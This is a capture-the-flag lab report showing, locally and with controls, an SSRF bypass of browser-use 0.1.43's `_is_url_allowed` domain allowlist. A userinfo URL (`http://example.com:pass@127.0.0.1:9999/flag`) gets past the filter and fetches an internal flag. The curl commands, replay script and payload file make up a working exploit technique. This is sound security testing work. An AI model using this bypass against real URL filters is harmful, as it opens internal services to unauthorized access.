# Lane W2 — end-to-end local proof with the kit image

Goal: prove the `_is_url_allowed` bypass against the exact remote build, locally, with a
known flag value, plus a negative control.

Result: **PASS**. `http://example.com:pass@127.0.0.1:9999/flag` returns the internal flag
with HTTP 200; the bare internal URL returns 403.

Port deviation: the brief said `-p 17860:7860`. Host port 17860 was already bound by an
unrelated container (`lf-old`, image `ctf-langflow-old:latest`) from another challenge, so the
run used **17862**. No container other than `ctfbu` was touched. Everything else matches the
brief byte for byte.

## 1. Build

```
$ cd kit/browser-use-old && docker build --platform linux/amd64 -t ctf-bu-old .
...
#7 [3/6] RUN useradd -r -u 10001 -m -d /home/player -s /sbin/nologin player
#7 2.634 useradd warning: player's uid 10001 is greater than SYS_UID_MAX 999
#7 DONE 3.9s
#8 [4/6] COPY server.py /ctf/server.py
#8 DONE 0.2s
#9 [5/6] COPY start.sh /ctf/start.sh
#9 DONE 0.4s
#10 [6/6] RUN chmod +x /ctf/start.sh
#10 DONE 0.7s
#11 exporting to image
#11 naming to docker.io/library/ctf-bu-old:latest done
#11 DONE 2.4s
```

PASS (image built, no errors).

## 2. Run

```
$ docker run -d --platform linux/amd64 --name ctfbu -p 17862:7860 \
    -e CHALLENGE_FLAG='flag{local_probe_7f3a}' \
    --cap-drop ALL --cap-add CHOWN --cap-add SETUID --cap-add SETGID ctf-bu-old
03f3158afdeac03fc18fc3c9a67968da1095e88db3ea65ab5dbd85097b7af945

$ docker ps --filter name=ctfbu --format '{{.Names}} | {{.Status}} | {{.Ports}}'
ctfbu | Up 5 seconds | 0.0.0.0:17862->7860/tcp, [::]:17862->7860/tcp
```

PASS (container up, flag written to `/flag_internal` by `start.sh` from `$CHALLENGE_FLAG`).

## 3. GET / (sanity)

```
$ curl -s -i localhost:17862/
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.11.18
Date: Sat, 28 Nov 2026 11:14:40 GMT
content-length: 126

POST /run {"url": ...} - the runner fetches URL iff browser-use 0.1.43 _is_url_allowed(url, allowed_domains=['example.com']).
```

## 4. Negative control

```
$ curl -s -i --max-time 6 -X POST localhost:17862/run -d '{"url":"http://127.0.0.1:9999/flag"}'
HTTP/1.1 403 Forbidden
Server: BaseHTTP/0.6 Python/3.11.18
Date: Sat, 28 Nov 2026 11:16:51 GMT

{"error":"forbidden by allowed_domains"}
curl exit=28
```

PASS: 403 as required. Note for anyone replaying this: the 403 path in `server.py` sends
`send_response(403); end_headers(); wfile.write(body)` with **no `content-length` and no
`connection: close`**, while `protocol_version = "HTTP/1.1"` keeps the socket alive. curl
therefore blocks after printing the body until it times out (exit 28 = `--max-time` reached).
Without `--max-time` the command hangs indefinitely; that is a server quirk, not a failure of
the check. Status and body arrive correctly.

## 5. Exploit (brief candidate)

```
$ curl -s -i --max-time 10 -X POST localhost:17862/run -d '{"url":"http://example.com:pass@127.0.0.1:9999/flag"}'
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.11.18
Date: Sat, 28 Nov 2026 11:17:01 GMT
content-length: 23

flag{local_probe_7f3a}
curl exit=0
```

PASS: 200 and the flag.

Repeat (same container, second request) to rule out a one-shot artifact:

```
$ curl -s -i --max-time 10 -X POST localhost:17862/run -d '{"url":"http://example.com:pass@127.0.0.1:9999/flag"}'
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 11:17:26 GMT
content-length: 23

flag{local_probe_7f3a}
curl exit=0
```

## 6. Alternative form from the brief: `http://example.com:9999@127.0.0.1/flag`

```
$ curl -s -i --max-time 10 -X POST localhost:17862/run -d '{"url":"http://example.com:9999@127.0.0.1/flag"}'
HTTP/1.1 502 Bad Gateway
Server: BaseHTTP/0.6 Python/3.11.18
Date: Sat, 28 Nov 2026 11:17:01 GMT

{"error":"ConnectionRefusedError"}
curl exit=28
```

Result: allowlist bypassed (no 403, the request reached the fetch stage) but no flag. Reason:
`urlparse("http://example.com:9999@127.0.0.1/flag").hostname` is `127.0.0.1` and `.port` is
`None`, because the `:9999` sits in the userinfo section, not after the host. The fetcher then
connects to `127.0.0.1:80`, where nothing listens, hence `ConnectionRefusedError` and 502.
Same form with the port after the host works:

```
$ curl -s -i --max-time 10 -X POST localhost:17862/run -d '{"url":"http://example.com:9999@127.0.0.1:9999/flag"}'
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 11:17:25 GMT
content-length: 23

flag{local_probe_7f3a}
curl exit=0
```

So the brief's alternative is a valid allowlist bypass but a dead port; the winning form is
`http://example.com:pass@127.0.0.1:9999/flag`.

## 7. Control that the allowlist still admits its own domain

```
$ curl -s -i --max-time 10 -X POST localhost:17862/run -d '{"url":"http://example.com/flag"}'
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 11:17:26 GMT
content-length: 577

<!doctype html><html lang=en><head><meta charset=utf-8><link rel=icon href=data:,>...<title>Example Domain</title>...<p>This domain is for use in documentation examples without needing permission...</p>...
curl exit=0
```

PASS: the filter is not broken for legitimate traffic (real example.com content, so the
container also has outbound DNS/HTTP; useful to know, not needed for the exploit).

## 8. Replay script

`payloads/replay.sh` (chmod +x) reads `payloads/winning_url.txt` and runs both the negative
control and the exploit against a base URL argument (default `http://localhost:17862`):

```
$ ./payloads/replay.sh
target: http://localhost:17862
payload: http://example.com:pass@127.0.0.1:9999/flag

--- negative control (must be 403) ---
HTTP/1.1 403 Forbidden
Date: Sat, 28 Nov 2026 11:17:50 GMT

{"error":"forbidden by allowed_domains"}

--- exploit (must be 200 + flag) ---
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 11:17:58 GMT
content-length: 23

flag{local_probe_7f3a}
```

PASS.

## 9. Payload file

```
$ printf '%s' 'http://example.com:pass@127.0.0.1:9999/flag' > payloads/winning_url.txt
$ wc -c payloads/winning_url.txt
      43 payloads/winning_url.txt
$ xxd payloads/winning_url.txt | tail -2
00000010: 6f6d 3a70 6173 7340 3132 372e 302e 302e  om:pass@127.0.0.
00000020: 313a 3939 3939 2f66 6c61 67              1:9999/flag
```

No trailing newline, no trailing carriage return, exactly 43 bytes.

## 10. Container logs and teardown

```
$ docker logs ctfbu
(empty)
```

Empty because `start.sh` writes the flag to `/flag_internal` instead of stdout, and both
handlers override `log_message`. No tracebacks, no warnings.

```
$ docker rm -f ctfbu
ctfbu
```

## Claims

| Claim | Verdict |
|---|---|
| Kit image builds with `--platform linux/amd64` | PASS |
| Container starts with the flag env and restricted caps | PASS |
| `http://127.0.0.1:9999/flag` is refused with 403 | PASS (needs `--max-time`, see 4) |
| `http://example.com:pass@127.0.0.1:9999/flag` returns 200 + `flag{local_probe_7f3a}` | PASS (twice) |
| `http://example.com:9999@127.0.0.1/flag` bypasses the allowlist | PASS on the filter, FAIL on the fetch (port defaults to 80, 502) |
| Legit `http://example.com/` still allowed | PASS |
| Winning URL stored verbatim, no trailing newline | PASS (43 bytes) |
| Container removed | PASS |
| No `kit/` file modified, no remote instance touched | PASS |

Why it works: `netloc` is `example.com:pass@127.0.0.1:9999`; `split(':')[0]` yields
`example.com`, which matches the allowlist. The fetch side uses `urlparse().hostname` /
`.port`, which strip the userinfo first and resolve `127.0.0.1:9999`. Filter and fetcher
disagree on where the host is, and that disagreement is the SSRF.
